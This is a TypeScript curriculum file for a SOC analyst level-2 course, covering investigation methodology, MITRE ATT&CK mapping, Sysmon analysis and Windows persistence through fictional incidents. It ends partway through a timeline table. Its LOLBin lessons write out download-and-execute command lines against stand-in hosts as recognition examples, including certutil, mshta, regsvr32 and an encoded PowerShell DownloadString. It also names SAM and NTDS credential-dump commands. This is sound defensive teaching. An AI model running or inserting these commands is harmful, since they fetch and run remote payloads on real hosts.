// ============================================================
// CyberRange SOC — Academy curriculum · Level 2
// SOC Analyst L2 — Investigation & Response. 11 deep lessons.
// ============================================================
import type { AcademyTrack } from './academy-types'
import { insertLessons } from './academy-lesson-insert'
import { L2X_EXPANSION } from './academy-lessons-l2x'

export const L2_TRACK: AcademyTrack = {
  code: 'SOC-201',
  name: 'SOC Analyst Level 2 — Investigation & Response',
  tier: 'L2',
  examId: 'medium',
  blurb: 'The investigation bench: deep Windows and Linux artifact analysis, network traffic forensics, MITRE ATT&CK fluency, operational threat intelligence, malware triage, identity attacks, cloud monitoring, vulnerability management, and running containment end to end.',
  meta: {
    audience: 'L1 analysts with triage experience moving to investigation; aspiring L2 incident responders.',
    difficulty: 'Intermediate',
    prerequisites: 'SOC-101 (SOC Foundations) or equivalent L1 experience — the triage workflow, Windows/Linux fundamentals and basic SIEM queries are assumed.',
    outcomes: [
      'Plan investigations, preserve evidence, and build defensible multi-source incident timelines',
      'Investigate Windows hosts in depth: Sysmon, process trees, persistence mechanisms and LOLBins',
      'Correlate identity attacks, endpoint execution and network traffic into a scoped incident',
      'Triage malware safely from hashes, lineage and detonation evidence — and state what a hash alone cannot prove',
      'Investigate cloud control-plane incidents and exposed credentials from audit evidence',
      'Recommend proportionate containment, eradication and recovery, and write reports stakeholders act on',
    ],
    certificate: 'SOC Investigation Certificate',
  },
  lessons: insertLessons([




    // ----------------------------------------------------------
    {
      id: 'l2-12', title: 'Investigation methodology: planning, evidence and timelines', mins: 12,
      objectives: [
        'Plan an investigation by writing the question first and selecting sources second, ranked by availability and decay.',
        'Collect and preserve evidence in volatility order and state when a full image is required versus targeted collection.',
        'Construct defensible timelines under a single UTC clock, ordered by event time rather than alert time.',
        'Separate observed facts from hypotheses in every ticket and report line, using artifact language throughout.',
        'Scope incidents across hosts, users, data and window with proven-versus-suspected labels and apply chain-of-custody basics.',
      ],
      sections: [
        { h: 'Plan first: the question decides the sources', md: `Every good investigation starts with a written question, not a dashboard. **"Which hosts did this credential touch?"** implies different sources than **"did data leave?"** — write the question first, list the sources that could answer it, rank them by availability and decay (pcaps roll off in days, EDR in weeks, disk images last), then collect in that order. The anti-pattern is drowning in the biggest log pile first: an hour of index-random queries produces facts about everything and answers about nothing. Re-write the question at every pivot, and when no available source can answer it, record the question as a documented gap instead of quietly dropping it.` },
        { h: 'Collect and preserve: the order of volatility', md: `Evidence dies in a fixed order — memory and running state first, then network sessions, then disk, then backups — so collection follows the same order. Before containment touches a host, snapshot what will vanish: a memory image, or at minimum an EDR capture of the process tree, services, network connections and autoruns. Decide deliberately when a full disk image is justified — confirmed major incidents where a rebuild will destroy the only copy — versus targeted collection (event log exports, Sysmon, registry hives, specific directories). The unforgivable sequence is rebooting or reimaging before volatile capture; after that the timeline has a hole no tool can fill, and "the host was clean" becomes unfalsifiable.` },
        { h: 'Timelines: one clock, ordered by events not alerts', md: `A defensible timeline obeys three rules. **One clock**: convert every source to UTC at collection time and record the source per entry — mixing local time with Zulu time produces chronologies that are wrong in confident ways. **Order by events, not alerts**: an alert firing at 09:14 about a 02:14 logon belongs at 02:14; alert time is metadata about your detection, not about the attacker. **Gaps are entries**: "02:14–02:31, no telemetry, host offline" is a real line that stops a reviewer assuming you missed something. Build the timeline in the ticket as you work, not at the end from memory — memory is a lossy log store with no retention guarantee.` },
        { h: 'Facts versus hypotheses: the language discipline', md: `Write "the EDR observed LSASS access from a wscript process", never "the attacker dumped credentials" — the first is a fact a reviewer can check; the second is a story wearing the clothes of a fact. Scale the discipline up: a **fact** is what an artifact shows (a log line, a hash match, an event ID); a **hypothesis** is the explanation you are considering for those facts. Label every timeline entry and report sentence: **confirmed** (artifact in hand), **assessed** (multiple consistent facts, no direct artifact), or **suspected** (one weak signal). Hypotheses are the engine of investigation — they tell you what to collect next — but they stay visibly labeled, or the report becomes fiction with timestamps.` },
        { h: 'Scope: hosts, users, data, and what is proven', md: `Scoping answers four questions in writing: which hosts, which accounts, what data, over what window — each answer carrying its evidence reference and a proven-versus-suspected split. *Proven: j.alvarez credentials used on FRT-APP-02 (4624 Type 10, 02:31Z). Suspected: two additional hosts contacting the same C2 domain (proxy correlation, process unattributed).* The suspected list is not decoration; it is the hunt queue with a deadline, and each item either graduates to proven or is retired with a reason. Scope moves only through evidence, never through how urgent the meeting sounds — a scope that expands under executive pressure without artifacts will collapse at the post-incident review and take the report credibility with it.` },
        { h: 'Chain of custody: hashes, handlers, timestamps', md: `The moment a case might become legal, HR or an insurance matter — which you rarely control — custody rules apply: work on copies, hash originals and copies (SHA-256) and record both values, log every transfer (who, when, why, by what method), and keep everything in the restricted case evidence store. The custody log costs one row per touch; its absence can cost the evidentiary value of the entire collection. The L2 minimum on every case: hash at creation for every exported log, image or memory dump; an entry in the custody log; and the tool and version used recorded alongside. You are not preparing for court most weeks — you are preparing for the week you cannot see coming.` },
        { h: 'Worked timeline: CRIMSON TOLL at Meridian Freight', md: `The fictional **CRIMSON TOLL** campaign shows the method end to end: facts and hypotheses separated, and the gap that matters — egress was never captured — kept as a visible line rather than a silence. The link between the VPN logon and the RDP session is a hypothesis until an artifact connects them; the beacons are facts carrying an interpretation.
| Time (UTC) | Observed event | Source | Fact | Hypothesis it supports |
| --- | --- | --- | --- | --- |
| 02:14Z day 1 | VPN logon as j.alvarez from 198.51.100.77 | VPN auth log | CONFIRMED | Stolen or valid credential in use — actor versus traveler undetermined |
| 02:31Z day 1 | RDP logon (4624 Type 10) to FRT-APP-02 as j.alvarez | Windows Security log | CONFIRMED | Same actor pivoted from VPN into the app server |
| 02:51Z day 1 | Run key TollHelper value set; scheduled task created (4698) | Sysmon 13 + Security 4698 | CONFIRMED | Persistence installed by a process running as j.alvarez |
| days 1–9 | Beacon every 60s ±12s to updates-cdn[.]example | Proxy and DNS logs | CONFIRMED | Implant C2 channel on FRT-APP-02 |
| 03:58Z day 9 | 212 MB freight-rates.7z written to %TEMP% | Sysmon 11 | CONFIRMED | Staging for exfiltration — content and destination unproven |
| — | No matching outbound transfer of the archive in any retained log | Absence across proxy, firewall, netflow | GAP | Exfiltration neither proven nor excluded; capture window may be too short |` },
        { h: 'Reading the CRIMSON TOLL table like an L2', md: `Three things the table does that a chat summary cannot. It separates proof from story: the 02:31Z RDP is a fact, the same-actor link is a hypothesis until process attribution or a session artifact connects the two logons. It makes the next collection step obvious: the egress gap points directly at the two queries that matter — re-query proxy and firewall logs with longer retention, and hash-search freight-rates.7z or its archive pattern across file servers and endpoints. And it keeps the report honest about confidence: nine days of metronomic beacons plus a 212 MB staging archive is a strong assessed exfiltration case with zero direct egress evidence, and saying exactly that is more credible than quietly implying a transfer you never saw.` },
      ],
      tips: [
        'Write the investigative question before the first query, and re-write it at every pivot — sources are chosen by the question, never the other way around.',
        'Use artifact language in every timeline and report line — "the EDR observed", "the log shows" — rather than actor language, unless you hold the artifact that proves intent.',
        'Snapshot volatile evidence before containment; after a reboot, the gap in your timeline is permanent.',
      ],
      worked: {
        scenario: 'Alert at 08:10Z: the service account svc-reports authenticated from a third host it has never used (WS-MKT-044), and one Sysmon 10 event against lsass.exe fired on that host overnight. The host owner wants WS-MKT-044 reimaged immediately to clear the alert, and the change board meets in 20 minutes.',
        steps: [
          { action: 'Write the two investigative questions before touching anything', detail: 'Question one: did the svc-reports credential leak, or was this an authorized operator using the account interactively? Question two: did anything on WS-MKT-044 use what the LSASS exposure offered? These two questions select the sources — authentication logs for 4624 and 4625 patterns across all hosts, Sysmon 10 context, EDR process telemetry — in that order, before any reboot discussion.' },
          { action: 'Preserve volatile evidence ahead of the rebuild request', detail: 'EDR live-response captures the running process list with parent PIDs, the service list, network connections and a memory capture of the suspicious process; the collection is hashed with SHA-256 and logged into the case store with tool versions. Minutes later the reimage request arrives approved — and nothing of investigative value was lost, because collection was sequenced against volatility.' },
          { action: 'Read the authentication pattern for the service account', detail: '4624 events for svc-reports across the estate show a clean history: nightly Type 4 batch logons from the report server for 14 months, then one Type 9 logon on WS-MKT-044 at 03:12Z — outside every batch window. Interactive-style use of a service account is the signature of a human or tool reusing the credential, not the account doing its scheduled job.' },
          { action: 'Attribute the LSASS access event before judging it', detail: 'The Sysmon 10 event resolves to a backup-agent process with grantedAccess 0x1410 — the vendor documented nightly pattern present on all 200 endpoints. Without the grantedAccess check this would have been escalated as credential theft; with it, the hypothesis shifts entirely to credential misuse and the backup agent is retired from the hunt.' },
          { action: 'Close scope with facts and an explicit unknown', detail: 'Proven: svc-reports used interactively at 03:12Z on WS-MKT-044 (4624 Type 9, outside every batch window). Not evidenced: any process on that host performing credential dumping, since the LSASS access is vendor-documented benign. Suspected: the credential was pulled from a script file on the same host, which is where the next collection step points. The rebuild proceeds with the evidence store holding everything that mattered.' },
        ],
        verdict: 'Both questions closed with artifacts: the svc-reports usage on WS-MKT-044 was anomalous interactive use (4624 Type 9 at 03:12Z outside all batch windows), and the LSASS event was the documented benign pattern of the backup agent (grantedAccess 0x1410), not credential theft. Evidence: the authentication timeline, the Sysmon 10 record with access mask, and the EDR volatile capture hashed and stored before rebuild. Unknown: how the credential reached WS-MKT-044 — the suspected script-file source was never confirmed because the host was reimaged on schedule.',
      },
      mistakes: [
        'Treating "the attacker did X" as a finding. Without an artifact, attacker-intent statements are hypotheses, and reports that blur this line get torn apart in review.',
        'Letting containment outrun collection. A host that is rebooted or reimaged before its memory and process state are captured takes its story with it — the timeline hole is permanent.',
        'Building the timeline from alert timestamps. Alerts fire late; ordering a chronology by when your sensors noticed rather than when events happened hides attacker dwell and inflates your response speed.',
        'Skipping the custody log on internal-only cases. Cases change legal character months later, and a collection whose handlers cannot be listed may be excluded exactly when it matters.',
      ],
      practice: {
        guided: 'Using the CRIMSON TOLL table, classify each row as fact, hypothesis or gap. Then write the two next-collection queries the egress gap demands and name the source that would answer each.',
        challenge: 'A host owner offers you 15 minutes before reimaging a suspected host. List, in volatility order, the five artifacts you would capture and the investigative question each could answer, then justify what you would drop if only 5 minutes remained.',
      },
      takeaway: 'This methodology runs under every investigation you will lead as L2: question before sources, volatility-ordered collection, a UTC timeline built as you work, facts labeled separately from hypotheses, and evidence hashed and logged from the first hour. The CRIMSON TOLL exercise is the template — including the discipline of leaving the egress question visibly open, because a report that admits its gaps is the one leadership can act on.',
      killChain: ['Installation', 'Command and Control', 'Actions on Objectives'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-04', title: 'MITRE ATT&CK in depth', mins: 10,
      objectives: [
        'Navigate tactics, techniques, sub-techniques and procedures and explain how the levels relate.',
        'Map observed behavior to technique IDs with evidence references, never malware brand names.',
        'Use the tactic sequence as a scoping checklist during live compromise investigations.',
        'Contribute to detection coverage heatmaps by reporting which techniques fired, were detected or were missed.',
        'Communicate findings using ATT&CK IDs plus plain language for precise cross-team handoffs.',
      ],
      sections: [
        { h: 'The structure: tactics, techniques, procedures', md: `**ATT&CK** is a knowledge base of adversary behavior organized as: **Tactics** (the *why* — the attacker's goal at a stage: Reconnaissance, Resource Development, Initial Access, Execution, Persistence, Privilege Escalation, Stealth, Defense Impairment, Credential Access, Discovery, Lateral Movement, Collection, Command & Control, Exfiltration, Impact — 15 tactics in the current v20 matrix, where the old Defense Evasion split into Stealth + Defense Impairment) → **Techniques** (the *how* — T1566 Phishing, T1059 Command & Scripting Interpreter) → **Sub-techniques** (T1566.002 Spearphishing Link). **Procedures** are the specific implementations by real actors. Enterprise matrices cover Windows/Linux/macOS/Cloud/Network/IaaS/Containers.` },
        { h: 'From alert to technique: the mapping discipline', md: `Map **observed behavior**, not malware names. A "PowerShell downloading a script" is not one technique — the download is **T1105 Ingress Tool Transfer**, the execution is **T1059.001 PowerShell**, the encoding is **T1027 Obfuscation**. The mapping questions: what did the attacker *want* (tactic), what *mechanism* did they use (technique), what *evidence* proves it (your artifacts)? A technique mapping without an evidence reference is an opinion; with one, it is intelligence.` },
        { h: 'Using ATT&CK as an investigation checklist', md: `When scoping a compromise, walk the tactics as questions: How did they get in (Initial Access)? What ran (Execution)? How do they stay (Persistence — check Run keys, tasks, services, WMI)? How do they hide, and what did they break (Stealth — masquerading, obfuscation; Defense Impairment — log clearing, AV disabling)? What did they take (Credential Access — LSASS, Kerberoasting)? Where did they go (Lateral Movement — 4624 type 3, SMB, WinRM)? The matrix converts "I don't know what else to check" into a systematic sweep.` },
        { h: 'Detection coverage and gap analysis', md: `Mature SOCs map every detection rule to its technique IDs, producing a **coverage heatmap**. Gaps — unmonitored techniques relevant to your threat model — drive detection-engineering priorities. As L2 you feed this loop: every incident post-mortem should answer "which techniques did the attacker use, which did we detect, which did we miss?" That answer becomes next quarter's detection backlog.` },
        { h: 'ATT&CK in communications', md: `ATT&CK IDs are a shared professional language: "\`T1021.001 RDP\` lateral movement from WS-FIN-04 to DC-01" is instantly precise to any SOC, vendor, or auditor. Use IDs *plus* plain-language names (never IDs alone — say the technique too). For leadership, translate tactics into business phases: "they have credentials (Credential Access) and are moving toward the servers (Lateral Movement)" — the tactic names are already nearly plain English.` },
      ],
      tips: [
        'Map behavior, not malware brand names. "Emotet" tells you nothing durable; "T1566.001 + T1059.001 + T1105" describes a repeatable pattern you can detect.',
        'In every post-incident review, list which ATT&CK techniques were used, detected, and missed. That list is your detection backlog.',
      ],
      worked: {
        scenario: 'You inherit a closed L1 ticket: PowerShell ran on HR-WS-231 from a macro document, downloaded a second stage, and the ticket says only Emotet. Your task is to produce the ATT&CK mapping for the post-mortem with evidence per technique.',
        steps: [
          { action: 'Break the closed alert into observable attacker behaviors', detail: 'From the EDR timeline: the user opened Q3-bonuses.docm (T1566.001 Spearphishing Attachment), the macro spawned powershell.exe (T1059.001), the command used -enc wrapping a DownloadString (T1027 Obfuscation on the encoded layer), which fetched a VBS stager from a short-lived URL (T1105 Ingress Tool Transfer).' },
          { action: 'Attach one evidence artifact to every technique ID', detail: 'Each mapping cites its source: the Sysmon 1 command line for the PowerShell invocation, Sysmon 3 for the download destination, Sysmon 11 for the VBS drop path, and the mail gateway message ID for the attachment. The mapping survives challenge because every claim has a receipt.' },
          { action: 'Walk the tactics forward to find what the ticket missed', detail: 'Following the checklist: Execution is evidenced, but Persistence was never checked — Sysmon 13 shows an HKCU Run value added 90 seconds after the download, and Credential Access shows one EID 10 against lsass.exe from a wscript process. The checklist just found two missed findings in a closed ticket.' },
          { action: 'Record which techniques fired, were detected and were missed', detail: 'Detection review: the macro alert fired (T1059.001 detected), the Run key was not alerted (T1547.001 missed), and the LSASS access was not alerted (T1003.001 missed). Those two misses become post-mortem backlog items with owners and dates.' },
          { action: 'Write the handoff summary in shared ATT&CK language', detail: 'The handoff reads: initial access via T1566.001, execution via T1059.001, C2 via T1071.001, persistence via T1547.001, credential access attempted via T1003.001 — IDs plus names plus artifact references, usable by IR, detection engineering and auditors without translation.' },
        ],
        verdict: 'The correct mapping documents five techniques with per-claim evidence, and the disciplined tactic walk uncovered persistence (an HKCU Run key) and an attempted LSASS dump that the original Emotet-labeled ticket missed entirely. Evidence: EDR timeline artifacts attached to each technique ID. Unknown: whether the LSASS access succeeded, since the retained EID 10 event lacks the grantedAccess detail.',
      },
      mistakes: [
        'Mapping malware family names instead of behavior. Emotet is a label that mutates weekly; T1566.001 plus T1059.001 plus T1105 describes mechanics you can actually detect next week.',
        'Writing technique IDs with no evidence reference. A mapping without an artifact citation is an opinion, and post-mortems built on opinions do not survive audit or rebuttal.',
        'Stopping the mapping at the alert that fired. ATT&CK is a checklist — walking every tactic forward and backward from the alert is how missed persistence and credential access get found in closed tickets.',
      ],
      practice: {
        guided: 'Take the HR-WS-231 EDR timeline excerpt and produce the five-technique mapping table yourself, adding the evidence artifact you would cite for each row. Compare your mapping against the worked answer and mark any technique you missed.',
        challenge: 'An incident shows certutil downloading a payload, a new service installed, and ntdsutil running against a domain controller. Produce the mapping with tactic, technique ID and artifact class for each behavior, and flag which finding changes incident severity.',
      },
      takeaway: 'Every escalation you write as L2 should carry technique IDs with evidence references, and every scoping session should walk the tactics as a checklist — that is the operational use of ATT&CK, not matrix trivia. The HR-WS-231 case shows the payoff directly: the discipline found a missed Run key and an LSASS dump inside a ticket everyone had already closed.',
    },
    // ----------------------------------------------------------
    {
      id: 'l2-01', title: 'Windows investigation deep-dive: Sysmon, registry, LOLBins', mins: 12,
      objectives: [
        'Read the core Sysmon event IDs (1, 3, 8, 10, 11, 13, 22, 25) fluently and state the investigation pivot each one answers.',
        'Reconstruct an infection chain bottom-up from the parent-child process tree and pivot to hash, network and timeline when injection breaks the story.',
        'Detect LOLBin abuse by pairing Sysmon 1 process creations with Sysmon 3 network connections on the same process GUID.',
        'Enumerate the registry persistence locations worth sweeping on every compromised Windows host, from Run keys to image hijacks.',
        'Recognize the credential-theft signatures (LSASS access via EID 10, SAM hive saves, NTDS.dit access) that change incident severity.',
      ],
      sections: [
        { h: 'Sysmon: the event log that pays the bills', md: `**Sysmon** (System Monitor) is the free Microsoft driver that turns Windows into a telemetry firehose. The event IDs an L2 must read without hesitation:
| ID | Event | Pivot it answers |
| --- | --- | --- |
| 1 | Process creation (+command line, parent, hash) | Who launched what, from where |
| 3 | Network connection | Which process talked to which IP |
| 8 | CreateRemoteThread | Code injection |
| 10 | ProcessAccess | Credential theft (LSASS access!) |
| 11 | File creation | Where the payload landed |
| 13 | Registry value set | Run-key persistence |
| 22 | DNS query | C2/DGA domains per process |
| 25 | Process tampering | Process hollowing hints |` },
        { h: 'The process tree tells the infection story', md: `Read a compromise bottom-up by parentage: \`outlook.exe → winword.exe → cmd.exe → powershell.exe -enc <base64> → dropper.exe\` narrates *phishing → macro → encoded PowerShell → payload* in one glance. Attackers use **process injection** (event 8) and **hollowing** (event 25) precisely to break this story — a legit-signed \`svchost.exe\` with a bizarre command line or no service context is the tell. When the tree is broken, pivot on **hash + network + timeline** instead.` },
        { h: 'LOLBins: abuse of the signed and trusted', md: `Living-off-the-land binaries execute attacker intent **without dropping new files**. The classics and their tells:
- \`certutil.exe -urlcache -f http://x/p.exe\` — a certificate tool downloading files
- \`mshta.exe http://x/evil.hta\` — HTML app engine executing remote script
- \`rundll32.exe javascript:...\` — running script via a DLL loader
- \`regsvr32.exe /i:http://x.sct\` — "squiblydoo"
- \`bitsadmin.exe /transfer\` — download via the update service
Detection signature in one line: **system binaries performing network operations** (pair Sysmon 1 with Sysmon 3 by process GUID).` },
        { h: 'Registry: persistence and forensics gold', md: `Persistence keys to check on every compromised host: the **Run/RunOnce** keys (HKCU and HKLM \`...\\CurrentVersion\\Run\`), services (\`...\\CurrentVersion\\Services\`), Winlogon shell/userinit, image hijacks (\`Image File Execution Options\` debugger entries), and scheduled task registry traces. Forensic value beyond persistence: **ShimCache/AmCache** (program execution history), **MRU lists**, and typed paths record user activity long after logs roll.` },
        { h: 'Credential theft signatures', md: `The moment an attacker touches **LSASS** the incident changes severity: Sysmon **EID 10** with \`TargetImage: lsass.exe\` from anything other than AV/EDR (and \` grantedAccess 0x1010\` patterns) is the mimikatz-family signature — dump credentials → pass-the-hash → lateral movement is minutes away. Similar weight: \`reg save HKLM\\SAM/SYSTEM\`, \`ntdsutil\` snapshots of NTDS.dit, and \`vssadmin\` shadow-copy abuse on a DC. Any of these on a domain controller = all-hands incident.` },
        { h: 'Scheduled tasks, services and WMI persistence', md: `Three persistence mechanisms beyond registry: **scheduled tasks** (event 4698, or schtasks at creation; watch for tasks running from \`\\Temp\`), **new services** (event 7045 with a binary path in a user-writable directory), and **WMI event subscriptions** (the stealthiest — filter + consumer in \`root\\subscription\`, no new files). L2 closeout of any endpoint compromise includes sweeping all three across the fleet, not just the patient zero.` },
      ],
      tips: [
        'Sysmon Event 10 targeting lsass.exe from a non-EDR process is a severity-changing finding — treat it as confirmed credential theft and escalate immediately.',
        'Pair Sysmon 1 with Sysmon 3 by process GUID: "system binary making network connections" catches most LOLBin abuse in one query.',
      ],
      worked: {
        scenario: 'EDR flags certutil.exe on workstation WS-0142 making an outbound connection to 198.51.100.205:443. The process tree shows outlook.exe opening an html attachment, then mshta.exe, then certutil. You have Sysmon on the host and 48 hours of proxy logs.',
        steps: [
          { action: 'Pull the full Sysmon 1 process tree for WS-0142', detail: 'Filter event 1 by host for the last 6 hours and rebuild parentage: outlook.exe (PID 4188) spawned winword.exe, which spawned mshta.exe with the command line mshta.exe http://cdn-mailing[.]example/stats.hta, which spawned certutil.exe fetching a payload into the user temp directory. The chain narrates phishing link, remote HTA, payload download in one query.' },
          { action: 'Correlate Sysmon 3 network events by process GUID', detail: 'The certutil process GUID shows one connection to 198.51.100.205:443 lasting 47 seconds with 3.1 MB inbound — a certificate utility transferring megabytes is never benign. Proxy logs confirm the same destination served an executable to three other workstations earlier that morning, widening scope beyond patient zero before you leave the first host.' },
          { action: 'Check LSASS access and registry persistence on the host', detail: 'Query Sysmon 10 for TargetImage ending in lsass.exe: only the EDR service appears, so no credential dumping is evident. Sysmon 13 shows one new HKCU Run value named tbUpdater pointing at the same temp-directory payload, registered 40 seconds after the download — persistence exists and must be purged during containment.' },
          { action: 'Hash the payload and sweep the fleet', detail: 'The EDR provides the SHA-256 of the temp payload; a sandbox report labels it a loader family that sleeps 20 minutes before its first beacon. A fleet-wide search for the hash plus the HTA URL finds the same chain on three additional hosts, all opened from the same phishing wave at 09:12Z.' },
          { action: 'Confirm the delivery vector in mail telemetry', detail: 'The mail gateway shows 61 recipients received the message with the html attachment and 9 opened it. That ties the technical chain to the campaign, feeds the IOC package (HTA URL, payload hash, C2 IP), and decides whether you are scoping one host or one campaign.' },
        ],
        verdict: 'Confirmed phishing-delivered LOLBin loader infection on four hosts, not one: the outlook to mshta to certutil process tree, the certutil network connection on Sysmon 3, and the matching HKCU Run key prove delivery, execution and persistence. No LSASS access outside the EDR was observed, so credential theft is not evidenced. Unknown: whether the payload escalated privileges or moved laterally after its first beacon, because proxy retention ends 14 hours before detection.',
      },
      mistakes: [
        'Treating signed binaries as safe by name. Certutil, mshta and rundll32 are legitimately signed; only command line, parent process and network behavior reveal that they are abused.',
        'Escalating every Sysmon 10 against lsass.exe without checking the source process and grantedAccess. Backup agents and EDR touch LSASS routinely — the caller and the access mask decide, not the target alone.',
        'Stopping at patient zero. The first host that alerts is rarely the only host, and a hash-only sweep misses every payload variant from the same campaign.',
      ],
      practice: {
        guided: 'Rebuild the WS-0142 process tree from the Sysmon 1 export and identify the exact command line of the mshta stage, plus the parent-child pair that breaks normal Office behavior. Then write the one-line detection join (Sysmon 1 to Sysmon 3 by process GUID) that would have caught certutil before any hash existed.',
        challenge: 'An alert shows regsvr32.exe spawning from winword.exe on a finance workstation. Choose your first three queries, name the abuse pattern, and state which single artifact would most raise or lower your confidence before containment.',
      },
      takeaway: 'Every Windows triage you run as L2 starts here: pull the process tree, pair process creation with network events, sweep the registry persistence locations, and check LSASS access before sizing the incident. The WS-0142 pattern — mail, script interpreter, LOLBin, temp payload, Run key — is the template behind a large share of real intrusions, so these queries become muscle memory on shift.',
      killChain: ['Delivery', 'Installation', 'Command and Control'],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-13', title: 'Persistence and suspicious execution: Run keys, services, tasks and LOLBins', mins: 12,
      objectives: [
        'Interpret Registry Run and RunOnce persistence from Sysmon 12/13, weighing HKLM versus HKCU context and abuse values.',
        'Distinguish service installation (Event 7045) from process creation (Sysmon EID 1) and pivot between them correctly.',
        'Evaluate scheduled tasks (4698/4699), WMI subscriptions and COM hijacking as persistence mechanisms.',
        'Recognize suspicious PowerShell patterns (4104, -enc, -w hidden, AMSI blocks) and LOLBin command lines on sight.',
        'Correlate install event, file creation, autorun registration and first egress into a defensible execution timeline while clearing benign automation.',
      ],
      sections: [
        { h: 'Run and RunOnce keys: HKLM, HKCU and the Sysmon view', md: `Run keys remain the most common persistence you will actually find. HKLM values execute for any user at boot and usually need admin rights to write; HKCU values execute for that user at logon — so an HKCU Run value written by a process running as a service account is immediately interesting. Sysmon EID 12 (registry object create/delete) and EID 13 (value set) give you the write event with process attribution, which the Security log alone cannot provide. Common abuse shape: value data pointing under AppData, ProgramData or the temp directory, random-ish names, or data wrapping regsvr32 and rundll32 around a DLL. Reading three real rows:
| Sysmon 13 TargetObject | Value data written | Read |
| --- | --- | --- |
| HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive | "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe" /background | Benign vendor autostart |
| HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\TollHelper | C:\\Users\\j.alvarez\\AppData\\Roaming\\th.exe | Suspicious: user-writable path, unknown name, written at 02:51Z |
| HKLM\\SOFTWARE\\...\\Run\\BackupAgent | C:\\Program Files\\MeridianBackup\\agent.exe /silent | Benign after CMDB and signature check |` },
        { h: 'Services: Event 7045 is not Sysmon EID 1', md: `Two different events describe service activity and confusing them wastes minutes. Windows Security event **7045** records a new service being **installed** — service name, binary path, start type, and the account that installed it. Sysmon **EID 1** records a **process creation**, including svchost.exe instances hosting already-installed services. The working pattern: on a 7045, judge the binary path (user-writable directory? unsigned? odd name?) and pivot to Sysmon 1 to find the process that wrote it; on an EID 1 for PSEXESVC or similar remote-execution artifacts, pivot back to 7045 to find when the service was installed and by whom. A service binary under a user profile or temp path with automatic start is a persistence finding regardless of its name:
| Event | Key fields | Read |
| --- | --- | --- |
| 7045 | ftxUpdateSrv; binary under svc-bkp AppData Local; start: auto | Malicious lean: user-writable path, unknown to CMDB |
| 7045 | MeridianAV; C:\\Program Files\\MeridianAV\\avsvc.exe | Benign if CMDB-listed and signed |
| Sysmon 1 | PSEXESVC.exe spawned under system on FRT-APP-02 | Investigate: remote execution tool service, pivot to 7045 |` },
        { h: 'Scheduled tasks: 4698, 4699 and the camouflage paths', md: `Task creation is event **4698** (deletion **4699**) plus an XML file under the Tasks directory that you can read for actions and triggers — read both, because the event gives you the author and the XML gives you the behavior. The camouflage pattern to know: attacker tasks registered under folders named **Updates** or vendor-like paths (\\Updates\\PatchService), or actions referencing subfolders of legitimate product trees. Judge by the triplet: the trigger (logon, idle, daily at 03:15), the action (which binary, which arguments), and the account it runs as (a SYSTEM task written by a non-system process is notable). A task executing a VBS from AppData at every logon is persistence no matter how Microsoft-flavored its name sounds — and after any confirmed compromise, sweep the same task pattern fleet-wide, because attackers stage identical tasks everywhere they land.` },
        { h: 'WMI subscriptions and COM hijacking, briefly', md: `Two quieter mechanisms belong in every persistence sweep. **WMI event subscriptions** live in root\\subscription: a filter (what triggers) bound to a consumer (what runs) — no new file on disk, nothing in Run keys, which is why EID 19/20/21 (filter, consumer, binding registration) or an EDR query against the namespace is the only reliable check. **COM hijacking** abuses user-writable registry paths (HKCU Software\\Classes\\CLSID) that the system consults before machine defaults: point a missing or overridden InprocServer32 at your DLL and it loads inside a legitimate process. Both are rarer than Run keys and tasks but standard in mature actor tooling, and neither produces the loud 7045-style events that make junior sweeps feel complete — include them or the sweep is not a sweep.` },
        { h: 'Suspicious PowerShell: 4104, -enc, -w hidden and AMSI', md: `Script-block logging (**event 4104**, PowerShell operational log) records the actual script content even when the command line was encoded — read 4104 first and let it deobfuscate for you, then confirm against the -enc base64 on the Sysmon 1 command line. Command-line flags deserving a second look: -enc/-e (encoded command), -w hidden and -WindowStyle Hidden, -nop (no profile), and DownloadString, DownloadFile or Invoke-Expression patterns inside the block. **AMSI context**: when the antimalware scan interface flags a script, the Defender or EDR event names the content that tripped it — an AMSI block followed by the same script re-executing in small chunks is an evasion attempt and is itself a finding. Legitimate admins also use -enc for quoting convenience, so judge with parent process and user context before you judge by flags alone.` },
        { h: 'LOLBin command lines you will actually see', md: `These are the shapes worth recognizing on sight — signed system binaries doing work their names never implied:
\`\`\`
certutil.exe -urlcache -split -f https://updates-cdn.example/toll.bin %TEMP%\\th.exe
mshta.exe https://cdn-updates.example/a.hta
rundll32.exe C:\\Users\\j.alvarez\\AppData\\Roaming\\toll.dll,StartToll
regsvr32.exe /u /n /s /i:https://updates-cdn.example/config.sct scrobj.dll
powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABTAHkAcwB0AGUAbQAuAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACIAaAB0AHQAcABzADoALwAvAHUAcABkAGEAdABlAHMALQBjAGQAbgAuAGUAeABhAG0AcABsAGUALwBzAHQALgBwAHMAMQAiACkA
\`\`\`
Each line pairs a trusted binary with network access or script execution — the detection signature from the l2-01 lesson (Sysmon 1 joined to Sysmon 3 by process GUID) catches all five without writing a rule per binary. Judge the whole line: arguments, parent process, user context, and what happened next on the host.` },
        { h: 'Benign automation that mimics every one of these', md: `Every mechanism above has a legitimate twin that will page you at 3 a.m. if you have never seen it. **SCCM and Intune pushes** install services (7045 rows named like CcmExec or the Intune Management Extension), register scheduled tasks and spawn PowerShell — indistinguishable from an implant until you check publisher and change calendar. **Vendor updaters** refresh HKCU and HKLM Run values on the hour; **backup agents** touch LSASS nightly with documented access masks; **admin maintenance** registers tasks in change windows with names like PatchCheck pointing at script paths. The defensible order: CMDB and software inventory first, publisher signature second, change calendar third — and only then, malicious. A false positive here is cheap; a missed install is not, which is exactly why the checks run in a fixed order instead of on gut feel.` },
        { h: 'The defensible execution timeline', md: `Suspicious execution is proven by correlation, not by any single event. Build the chain — all four links sharing process, user and host: installation event (7045, 4698 or the Sysmon 13 write) → binary file creation (Sysmon 11, with hash) → autorun registration or task XML written → first network egress by that binary (Sysmon 3 or Zeek). One host, three log sources, one story:
| Time (UTC) | Event | Source |
| --- | --- | --- |
| 02:47:12Z | toll.bin downloaded (certutil child of mshta) | Sysmon 1/3 |
| 02:47:31Z | th.exe written to AppData Roaming | Sysmon 11 |
